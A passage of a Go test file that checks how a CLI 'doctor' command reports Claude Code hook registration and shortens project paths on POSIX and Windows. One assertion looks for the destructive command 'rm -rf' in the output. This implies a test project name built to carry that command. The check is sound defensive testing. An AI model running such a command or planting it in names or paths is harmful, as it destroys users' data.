			"all 2 hook events are registered (.claude/settings.json, /home/u/.claude/plugins/cache/s/hooks/hooks.json)"},
		{"warn", Wiring{Required: req, Project: project, Sources: []string{"/home/u/.claude/settings.json"}, Warnings: []string{readErr}}, Warn,
			"all 2 hook events are registered, but cannot read .claude/settings.json: open .claude/settings.json: permission denied"},
		{"fail", Wiring{Required: req, Project: project, Missing: []string{"Stop"}, Fix: "hx plugin update x", Warnings: []string{parseErr}}, Fail,
			"Harness hooks are not registered for: Stop; also cannot parse .claude/settings.json: invalid character '}' looking for beginning of object key string"},
		{"project path alone", Wiring{Required: req, Project: project, Missing: []string{"Stop"}, Fix: "x", Warnings: []string{"no plugin found for " + project}}, Fail,
			"Harness hooks are not registered for: Stop; also no plugin found for ."},
		// Only a match that ends at a separator or at the end of the text
		// is the project (QA N7 of fix-doctor-reason-line).
		{"sibling path", Wiring{Required: req, Project: "/Users/me/work", Sources: []string{"/Users/me/.claude/settings.json"}, Warnings: []string{"cannot read /Users/me/work-claude/settings.json: permission denied"}}, Warn,
			"all 2 hook events are registered, but cannot read /Users/me/work-claude/settings.json: permission denied"},
		{"sibling with a space", Wiring{Required: req, Project: "/Users/me/work", Sources: []string{"/Users/me/work (copy)/x", "/Users/me/work/.claude/settings.json"}}, Pass,
			"all 2 hook events are registered (/Users/me/work (copy)/x, .claude/settings.json)"},
		{"project settings", Wiring{Required: req, Project: "/Users/me/work", Sources: []string{"/Users/me/work/.claude/settings.json"}}, Pass,
			"all 2 hook events are registered (.claude/settings.json)"},
		{"no project", Wiring{Required: req, Sources: []string{"/p/.claude/settings.json"}}, Pass,
			"all 2 hook events are registered (/p/.claude/settings.json)"},
		{"root project", Wiring{Required: req, Project: "/", Sources: []string{"/.claude/settings.json"}}, Pass,
			"all 2 hook events are registered (/.claude/settings.json)"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			w := tt.w
			results := Run(context.Background(), []Check{{Name: NameHooks, Run: func(context.Context) Result { return Hooks(testHarness, w, 4777) }}})
			r := results[0]
			if r.Status != tt.status || r.Reason != tt.reason {
				t.Errorf("Hooks = %v %q, want %v %q", r.Status, r.Reason, tt.status, tt.reason)
			}
			if strings.Contains(r.Reason, "rm -rf") || strings.Contains(r.Reason, "  ") {
				t.Errorf("reason holds the project name or a space run: %q", r.Reason)
			}
		})
	}
}

// TestProjectRelativeWindows (QA N7 of fix-doctor-reason-line, design D8):
// with goos windows, "\\" is a separator too, so a sibling of the project
// keeps its path and a project file is shown relative. It runs on every OS.
func TestProjectRelativeWindows(t *testing.T) {
	withGOOS(t, "windows")
	project := `C:\Users\me\work`
	for _, tt := range []struct{ in, want string }{
		{`C:\Users\me\work-claude\settings.json`, `C:\Users\me\work-claude\settings.json`},
		{`C:\Users\me\work\.claude\settings.json`, `.claude\settings.json`},
		{`cannot read C:\Users\me\work\.claude\settings.json: denied; also C:\Users\me\work-claude\x`, `cannot read .claude\settings.json: denied; also C:\Users\me\work-claude\x`},
		{`plugin for C:\Users\me\work`, `plugin for .`},
	} {
		if got := projectRelative(project, tt.in); got != tt.want {
			t.Errorf("projectRelative(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
	w := Wiring{Required: []string{"Stop"}, Project: project, Sources: []string{`C:\Users\me\work\.claude\settings.json`}, Warnings: []string{`cannot read C:\Users\me\work-claude\settings.json`}}
	if r := Hooks(testHarness, w, 4777); r.Reason != `all 1 hook events are registered, but cannot read C:\Users\me\work-claude\settings.json` {
		t.Errorf("Hooks reason = %q", r.Reason)
	}
	// The cli-diagnostics scenario "Sibling path with Windows separators":
	// two sources, no warning, so the passing reason names both.
	w = Wiring{Required: []string{"Stop"}, Project: project, Sources: []string{`C:\Users\me\work-claude\settings.json`, `C:\Users\me\work\.claude\settings.json`}}
	if r := Hooks(testHarness, w, 4777); r.Reason != `all 1 hook events are registered (C:\Users\me\work-claude\settings.json, .claude\settings.json)` {
		t.Errorf("Hooks reason with two sources = %q", r.Reason)
	}
	// On POSIX "\\" is a file name character: a match followed by it is
	// not a boundary.
	withGOOS(t, "linux")
	if got := projectRelative("/u/work", `/u/work\x and /u/work/y`); got != `/u/work\x and y` {
		t.Errorf("POSIX backslash: %q", got)
	}
}

// TestProjectRelativeOverlap: a match that is not at a boundary is kept,
// and a later match that starts inside it is still found (the "/ab/a" row:
// the match at 0 is followed by "b", the one at 3 ends the text). That
// later match has no left boundary, the out-of-scope case of design Risks;
// the row pins that the search goes on byte by byte rather than skipping a
// kept match whole.
func TestProjectRelativeOverlap(t *testing.T) {
	withGOOS(t, "linux")
	for _, tt := range []struct{ project, in, want string }{
		{"/a/a", "/a/a/a/x", "a/x"},
		{"/a/ab", "/a/a/ab/x", "/ax"},
		{"/a/ab", "/a/abc/a/ab", "/a/abc."},
		{"/w/x", "/w/x-/w/x/y", "/w/x-y"},
		{"/w/x", "/w/x/w/x", "w/x"},
		{"/ab/a", "/ab/ab/a", "/ab."},
		{"/w/x", "", ""},
	} {
		if got := projectRelative(tt.project, tt.in); got != tt.want {
			t.Errorf("projectRelative(%q, %q) = %q, want %q", tt.project, tt.in, got, tt.want)
		}
	}
}
